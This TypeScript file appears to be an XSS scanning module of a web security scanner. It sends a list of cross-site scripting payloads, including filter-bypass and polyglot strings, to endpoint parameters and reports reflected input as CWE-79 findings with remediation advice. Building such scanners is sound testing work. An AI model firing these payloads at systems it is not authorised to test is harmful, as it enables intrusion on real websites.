import axios, { AxiosResponse } from 'axios';
import { parse } from 'node-html-parser';
import { SecurityFinding, Endpoint, AuthConfiguration } from '../types/security';
import { v4 as uuidv4 } from 'uuid';
import { logger } from '../utils/logger';

export class XssScanner {
    private readonly payloads = [
        // Basic XSS payloads
        '<script>alert("XSS")</script>',
        '<img src=x onerror=alert("XSS")>',
        '<svg onload=alert("XSS")>',
        '<iframe src="javascript:alert(\'XSS\')"></iframe>',
        '<body onload=alert("XSS")>',
        '<input onfocus=alert("XSS") autofocus>',
        '<select onfocus=alert("XSS") autofocus>',
        '<textarea onfocus=alert("XSS") autofocus>',
        '<keygen onfocus=alert("XSS") autofocus>',
        '<video><source onerror="alert(\'XSS\')">',
        '<audio src=x onerror=alert("XSS")>',

        // Event handler payloads
        'javascript:alert("XSS")',
        'onmouseover=alert("XSS")',
        'onfocus=alert("XSS")',
        'onblur=alert("XSS")',
        'onchange=alert("XSS")',
        'onclick=alert("XSS")',

        // Encoded payloads
        '%3Cscript%3Ealert(%22XSS%22)%3C/script%3E',
        '&lt;script&gt;alert("XSS")&lt;/script&gt;',
        '&#60;script&#62;alert("XSS")&#60;/script&#62;',

        // Filter bypass attempts
        '<ScRiPt>alert("XSS")</ScRiPt>',
        '<script>alert(String.fromCharCode(88,83,83))</script>',
        '<script>alert(/XSS/)</script>',
        '<script>alert`XSS`</script>',

        // DOM-based XSS
        '#<script>alert("XSS")</script>',
        'javascript:alert(document.domain)',
        'data:text/html,<script>alert("XSS")</script>',

        // CSS injection
        '<style>@import"javascript:alert(\'XSS\')";</style>',
        '<link rel=stylesheet href="javascript:alert(\'XSS\')">',

        // Template injection
        '{{alert("XSS")}}',
        '${alert("XSS")}',
        '#{alert("XSS")}',

        // Polyglot payloads
        'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//',
        '\';alert(String.fromCharCode(88,83,83))//\';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">\'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>'
    ];

    private readonly reflectionPatterns = [
        // Direct reflection patterns
        /<script[^>]*>.*?alert.*?<\/script>/i,
        /<img[^>]*onerror[^>]*>/i,
        /<svg[^>]*onload[^>]*>/i,
        /<iframe[^>]*src[^>]*javascript:/i,
        /<body[^>]*onload[^>]*>/i,
        /<input[^>]*onfocus[^>]*>/i,

        // Event handler patterns
        /on\w+\s*=\s*["\']?[^"\']*alert/i,
        /javascript:\s*alert/i,

        // Encoded patterns
        /&lt;script&gt;.*?alert.*?&lt;\/script&gt;/i,
        /&#60;script&#62;.*?alert.*?&#60;\/script&#62;/i
    ];

    async scan(baseUrl: string, endpoints: Endpoint[], authConfig?: AuthConfiguration): Promise<SecurityFinding[]> {
        const findings: SecurityFinding[] = [];

        logger.info(`Starting XSS scan for ${endpoints.length} endpoints`);

        for (const endpoint of endpoints) {
            try {
                const endpointFindings = await this.scanEndpoint(baseUrl, endpoint, authConfig);
                findings.push(...endpointFindings);
            } catch (error) {
                logger.error(`Error scanning endpoint ${endpoint.path}:`, error);
            }
        }

        logger.info(`XSS scan completed. Found ${findings.length} potential vulnerabilities`);
        return findings;
    }

    private async scanEndpoint(
        baseUrl: string,
        endpoint: Endpoint,
        authConfig?: AuthConfiguration
    ): Promise<SecurityFinding[]> {
        const findings: SecurityFinding[] = [];
        const headers = this.buildHeaders(authConfig, endpoint.headers);

        // Test query parameters for GET requests
        if (endpoint.method === 'GET' && endpoint.parameters) {
            const queryFindings = await this.testQueryParameters(baseUrl, endpoint, headers);
            findings.push(...queryFindings);
        }

        // Test body parameters for POST/PUT requests
        if (['POST', 'PUT', 'PATCH'].includes(endpoint.method) && endpoint.parameters) {
            const bodyFindings = await this.testBodyParameters(baseUrl, endpoint, headers);
            findings.push(...bodyFindings);
        }

        // Test path parameters
        const pathFindings = await this.testPathParameters(baseUrl, endpoint, headers);
        findings.push(...pathFindings);

        return findings;
    }

    private async testQueryParameters(
        baseUrl: string,
        endpoint: Endpoint,
        headers: Record<string, string>
    ): Promise<SecurityFinding[]> {
        const findings: SecurityFinding[] = [];
        const queryParams = endpoint.parameters?.filter(p => p.type === 'query') || [];

        for (const param of queryParams) {
            for (const payload of this.payloads) {
                try {
                    const url = `${baseUrl}${endpoint.path}?${param.name}=${encodeURIComponent(payload)}`;
                    const response = await axios.get(url, {
                        headers,
                        timeout: 10000,
                        validateStatus: () => true
                    });

                    const finding = this.analyzeResponse(response, endpoint, payload, param.name, 'query');
                    if (finding) {
                        findings.push(finding);
                    }

                    await this.delay(100);

                } catch (error) {
                    logger.debug(`Request failed for ${endpoint.path} with payload ${payload}:`, error.message);
                }
            }
        }

        return findings;
    }

    private async testBodyParameters(
        baseUrl: string,
        endpoint: Endpoint,
        headers: Record<string, string>
    ): Promise<SecurityFinding[]> {
        const findings: SecurityFinding[] = [];
        const bodyParams = endpoint.parameters?.filter(p => p.type === 'body') || [];

        for (const param of bodyParams) {
            for (const payload of this.payloads) {
                try {
                    const body = { [param.name]: payload };
                    const url = `${baseUrl}${endpoint.path}`;

                    const response = await axios({
                        method: endpoint.method.toLowerCase() as any,
                        url,
                        data: body,
                        headers: { ...headers, 'Content-Type': 'application/json' },
                        timeout: 10000,
                        validateStatus: () => true
                    });

                    const finding = this.analyzeResponse(response, endpoint, payload, param.name, 'body');
                    if (finding) {
                        findings.push(finding);
                    }

                    await this.delay(100);

                } catch (error) {
                    logger.debug(`Request failed for ${endpoint.path} with payload ${payload}:`, error.message);
                }
            }
        }

        return findings;
    }

    private async testPathParameters(
        baseUrl: string,
        endpoint: Endpoint,
        headers: Record<string, string>
    ): Promise<SecurityFinding[]> {
        const findings: SecurityFinding[] = [];

        const pathPatterns = [
            endpoint.path.replace(/\/\d+/, '/PAYLOAD'),
            endpoint.path.replace(/\/[^\/]+$/, '/PAYLOAD'),
            endpoint.path + '/PAYLOAD'
        ];

        for (const pattern of pathPatterns) {
            for (const payload of this.payloads.slice(0, 10)) { // Use fewer payloads for path testing
                try {
                    const url = `${baseUrl}${pattern.replace('PAYLOAD', encodeURIComponent(payload))}`;
                    const response = await axios.get(url, {
                        headers,
                        timeout: 10000,
                        validateStatus: () => true
                    });

                    const finding = this.analyzeResponse(response, endpoint, payload, 'path', 'path');
                    if (finding) {
                        findings.push(finding);
                    }

                    await this.delay(100);

                } catch (error) {
                    logger.debug(`Request failed for ${endpoint.path} with payload ${payload}:`, error.message);
                }
            }
        }

        return findings;
    }

    private analyzeResponse(
        response: AxiosResponse,
        endpoint: Endpoint,
        payload: string,
        paramName: string,
        paramType: string
    ): SecurityFinding | null {
        const responseText = response.data?.toString() || '';
        const contentType = response.headers['content-type'] || '';

        // Only analyze HTML responses
        if (!contentType.includes('text/html') && !contentType.includes('application/xhtml')) {
            return null;
        }

        // Check for direct payload reflection
        if (this.isPayloadReflected(responseText, payload)) {
            const severity = this.calculateXssSeverity(payload, responseText);

            return {
                id: uuidv4(),
                severity,
                category: 'Cross-Site Scripting (XSS)',
                title: 'XSS Vulnerability Detected',
                description: `Cross-site scripting vulnerability detected in ${paramType} parameter '${paramName}' of endpoint ${endpoint.path}`,
                endpoint: endpoint.path,
                method: endpoint.method,
                recommendation: 'Implement proper input validation, output encoding, and Content Security Policy (CSP). Use context-aware encoding for all user input.',
                cweId: 'CWE-79',
                evidence: `Payload: ${payload}, Reflected in response`,
                confidence: 0.9,
                timestamp: new Date()
            };
        }

        // Check for pattern-based reflection
        const patternMatch = this.checkReflectionPatterns(responseText, payload);
        if (patternMatch) {
            return {
                id: uuidv4(),
                severity: 'medium',
                category: 'Cross-Site Scripting (XSS)',
                title: 'Possible XSS Vulnerability',
                description: `Possible cross-site scripting vulnerability detected in ${paramType} parameter '${paramName}' of endpoint ${endpoint.path}`,
                endpoint: endpoint.path,
                method: endpoint.method,
                recommendation: 'Investigate the reflected content and implement proper input validation and output encoding.',
                cweId: 'CWE-79',
                evidence: `Payload: ${payload}, Pattern matched: ${patternMatch}`,
                confidence: 0.7,
                timestamp: new Date()
            };
        }

        // Check for DOM-based XSS indicators
        const domXssIndicator = this.checkDomXssIndicators(responseText, payload);
        if (domXssIndicator) {
            return {
                id: uuidv4(),
                severity: 'medium',
                category: 'Cross-Site Scripting (XSS)',
                title: 'Possible DOM-based XSS',
                description: `Possible DOM-based XSS vulnerability detected in ${paramType} parameter '${paramName}' of endpoint ${endpoint.path}`,
                endpoint: endpoint.path,
                method: endpoint.method,
                recommendation: 'Review client-side JavaScript code for unsafe DOM manipulation. Implement proper input validation and sanitization.',
                cweId: 'CWE-79',
                evidence: `Payload: ${payload}, DOM XSS indicator: ${domXssIndicator}`,
                confidence: 0.6,
                timestamp: new Date()
            };
        }

        return null;
    }

    private isPayloadReflected(responseText: string, payload: string): boolean {
        // Check for exact payload reflection
        if (responseText.includes(payload)) {
            return true;
        }

        // Check for URL-decoded reflection
        const decodedPayload = decodeURIComponent(payload);
        if (responseText.includes(decodedPayload)) {
            return true;
        }

        // Check for HTML-encoded reflection
        const htmlEncodedPayload = payload
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#x27;');

        if (responseText.includes(htmlEncodedPayload)) {
            return true;
        }

        return false;
    }

    private checkReflectionPatterns(responseText: string, payload: string): string | null {
        for (const pattern of this.reflectionPatterns) {
            if (pattern.test(responseText)) {
                return pattern.source;
            }
        }
        return null;
    }

    private checkDomXssIndicators(responseText: string, payload: string): string | null {
        const domIndicators = [
            /document\.write\s*\(/i,
            /innerHTML\s*=/i,
            /outerHTML\s*=/i,
            /document\.location/i,
            /window\.location/i,
            /eval\s*\(/i,
            /setTimeout\s*\(/i,
            /setInterval\s*\(/i
        ];

        for (const indicator of domIndicators) {
            if (indicator.test(responseText)) {
                return indicator.source;
            }
        }

        return null;
    }

    private calculateXssSeverity(payload: string, responseText: string): 'low' | 'medium' | 'high' | 'critical' {
        // Check if it's a script tag injection
        if (payload.includes('<script>') && responseText.includes('<script>')) {
            return 'high';
        }

        // Check for event handler injection
        if (payload.includes('onerror') || payload.includes('onload') || payload.includes('onclick')) {
            return 'high';
        }

        // Check for javascript: protocol
        if (payload.includes('javascript:')) {
            return 'medium';
        }

        // Check for iframe injection
        if (payload.includes('<iframe>')) {
            return 'medium';
        }

        return 'medium';
    }

    private buildHeaders(authConfig?: AuthConfiguration, endpointHeaders?: Record<string, string>): Record<string, string> {
        const headers: Record<string, string> = {
            'User-Agent': 'Servitor Security Scanner 1.0',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            ...endpointHeaders
        };

        if (authConfig) {
            switch (authConfig.type) {
                case 'bearer':
                    if (authConfig.token) {
                        headers['Authorization'] = `Bearer ${authConfig.token}`;
                    }
                    break;
                case 'basic':
                    if (authConfig.username && authConfig.password) {
                        const credentials = Buffer.from(`${authConfig.username}:${authConfig.password}`).toString('base64');
                        headers['Authorization'] = `Basic ${credentials}`;
                    }
                    break;
                case 'apikey':
                    if (authConfig.apiKey && authConfig.headerName) {
                        headers[authConfig.headerName] = authConfig.apiKey;
                    }
                    break;
            }
        }

        return headers;
    }

    private delay(ms: number): Promise<void> {
        return new Promise(resolve => setTimeout(resolve, ms));
    }
}